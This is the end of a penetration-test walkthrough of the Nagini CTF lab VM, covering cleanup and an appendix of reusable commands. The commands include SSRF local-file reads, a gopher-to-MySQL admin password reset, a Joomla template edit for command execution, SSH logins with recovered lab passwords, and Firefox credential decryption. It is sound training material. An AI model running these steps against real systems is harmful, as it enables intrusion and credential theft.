| `/home/snape/authorized_keys` | Attacker Ed25519 public key (`lab-pentest`) |
| `/home/hermoine/.ssh/authorized_keys` | Same public key, installed through SUID `su_cp` |
| `/tmp/authorized_keys` | World-readable copy of the public key (644) |
| `/var/www/html/shell.php` | **Not created** — write failed with permission denied |
| Web shell file | No standalone file dropped; the template `error.php` is the command execution primitive |

### Cleanup commands / actions

1. **Revert the VM** to a clean snapshot (recommended for lab reuse).
2. If reverting is not possible:
   - Restore `templates/protostar/error.php` from the original Protostar template (or remove the injected handler).
   - Change `site_admin` and `root` passwords.
   - Remove `/home/snape/authorized_keys`, `/home/hermoine/.ssh/authorized_keys`, and `/tmp/authorized_keys`.
3. **Remove temporary VirtualBox NAT rules** added during this assessment (runtime-only, not persistent). Inspect and delete them:

```powershell
VBoxManage showvminfo "Nagini" --machinereadable | Select-String "Forwarding"
# delete each rule by name, e.g.:
VBoxManage controlvm "Nagini" natpf1 delete "fwd80"
VBoxManage controlvm "Nagini" natpf1 delete "fwd22"
VBoxManage controlvm "Nagini" natpf1 delete "wsl80"
VBoxManage controlvm "Nagini" natpf1 delete "wsl22"
```

Rule names used during the assessment: `fwd<guest-port>` for the initial bulk candidate scan (`fwd21`, `fwd22`, … `fwd27017`), plus `wsl80`, `wsl22`, `wsl443t`, `wsl443u`. The unused rules (`fwd*` except 80/22, and the WSL 443 rules) were removed after testing; the four key rules **`fwd80`, `fwd22`, `wsl80`, `wsl22` remain active** for convenient lab access and can be deleted with the commands above.

---

## 10. Appendix — Reusable Commands

### 10.1 Web enumeration

```bash
# Kali WSL reaches the host-forwarded web port
TARGET=http://172.23.224.1:20080
gobuster dir -u "$TARGET" -w /usr/share/wordlists/dirb/common.txt -t 30
curl -s "$TARGET/note.txt"
curl -s "$TARGET/joomla/configuration.php.bak"
curl -s "$TARGET/joomla/administrator/manifests/files/joomla.xml" | grep -i version
```

### 10.2 SSRF checks

```bash
SSRF="$TARGET/internalResourceFeTcher.php"

# local file read
curl -s -G "$SSRF" --data-urlencode "url=file:///etc/passwd"

# internal port / listener enumeration
curl -s -G "$SSRF" --data-urlencode "url=file:///proc/net/tcp"
curl -s -G "$SSRF" --data-urlencode "url=file:///proc/net/udp"
```

### 10.3 Gopher/MySQL update — concept

```text
1. Build a MySQL client handshake response packet for user "goblin"
   with an empty authentication response.
2. Append a COM_QUERY packet containing the password update for
   joomla_users.username = 'site_admin', then append COM_QUIT.
3. Percent-encode every byte of the byte stream.
4. Place it after  gopher://127.0.0.1:3306/_
   and pass the resulting URL (URL-encoded) as the SSRF `url` parameter.
5. The stored password hash used was 47ec2dd791e31e2ef2076caf64ed9b3d
   (MD5 of test123456).
```

### 10.4 Joomla admin template edit

```text
GET  /joomla/administrator/index.php?option=com_templates&view=template&id=506&file=ZXJyb3IucGhw
POST (same URL): jform[source]=<modified error.php>, jform[extension_id]=506,
                 jform[filename]=error.php, task=template.apply, <csrf token>=1
Trigger: GET /joomla/index.php/nonexistent-trigger-xyz?cmd=id
```

### 10.5 SSH and credential recovery

```bash
# Port 22 is forwarded to 127.0.0.1:20022 on the host / 172.23.224.1:20022 from WSL
sshpass -p 'Love@lilly' ssh -p 20022 snape@172.23.224.1
ssh -i ~/.ssh/nagini_key -p 20022 hermoine@172.23.224.1

# Firefox credential decryption (key4.db + logins.json in profile dir)
python3 firepwd-ng.py -d /path/to/firefox-profile

# Root
sshpass -p '@Alohomora#123' ssh -p 20022 root@172.23.224.1
cat /root/horcrux3.txt
```

### 10.6 Useful target commands

```bash
# via www-data command handler (replace with URL-encoded command)
find / -iname '*horcrux*' -ls 2>/dev/null
cat /var/www/html/horcrux1.txt
cat /home/snape/.creds.txt | base64 -d

# as hermoine
cat /home/hermoine/horcrux2.txt
find /home/hermoine/.mozilla/firefox -name key4.db -o -name logins.json

# as root
cat /root/horcrux3.txt
```

### 10.7 Nmap command reference (Nagini)

```bash
TARGET=172.23.224.1     # Windows host gateway seen from Kali WSL
                        # forwards: 20022 -> guest 22, 20080 -> guest 80

# 1. Confirm forwarded ports are reachable (no host discovery)
nmap -Pn -p 20022,20080 --reason "$TARGET"

# 2. Service/version detection + default NSE scripts, save evidence
nmap -Pn -sC -sV -T4 -p 20022,20080 "$TARGET" -oN nmap_services.txt

# 3. SSH enumeration
nmap -Pn -p 20022 --script "banner,ssh-hostkey,ssh-auth-methods" "$TARGET"

# 4. HTTP header/method checks and NSE path discovery
nmap -Pn -sV -p 20080 --script "http-headers,http-title,http-methods,http-server-header" "$TARGET"
nmap -Pn -sV -p 20080 --script http-enum \
  --script-args http-enum.displayall=true "$TARGET" -oN nmap_http_enum.txt

# 5. All-in-one targeted scan
nmap -Pn -sV --version-light -T4 -p 20022,20080 \
  --script "banner,ssh-hostkey,ssh-auth-methods,http-title,http-headers,http-methods,http-server-header,http-enum" \
  "$TARGET" -oN nmap_targeted.txt

# 6. VirtualBox NAT check: temporary forward to guest 3306 (23306 -> 3306)
#    "open tcpwrapped" means NAT accepted the handshake but no MySQL service is exposed
nmap -Pn -sV --version-all -p 23306 --reason "$TARGET"
```

The raw Nmap transcripts from the assessment are stored in the `nmap/` folder alongside this report (`00_portstate.txt` through `06_mysql_forwarded_sv.txt`).

**Techniques that mattered**

- **`-Pn`** — the target address is a host gateway that responds to ARP; skipping host discovery avoided false negatives.
- **`--reason`** — showed `syn-ack` for the forwarded ports, confirming the SYN reached the VirtualBox NAT layer.
- **`-sV` / `--version-all`** — separated real services (OpenSSH, Apache) from VirtualBox NAT "tcpwrapped" artefacts.
- **`ssh-auth-methods`** — confirmed password authentication was enabled, justifying the use of credentials later found in `.creds.txt`.
- **`http-enum`** — NSE found `/joomla/administrator/` (301) and `server-status` / `icons` (403) without a separate directory-wordlist tool.
- **Port-mapping awareness** — Nmap sees the *forwarded* host ports (20022/20080), not the guest's real 22/80; findings were mapped back to the guest ports.
- **Saving evidence** — `-oN` keeps normal-format transcripts; `-oX` / `-oA` are convenient for parsers and write-ups.

---

*End of walkthrough.*
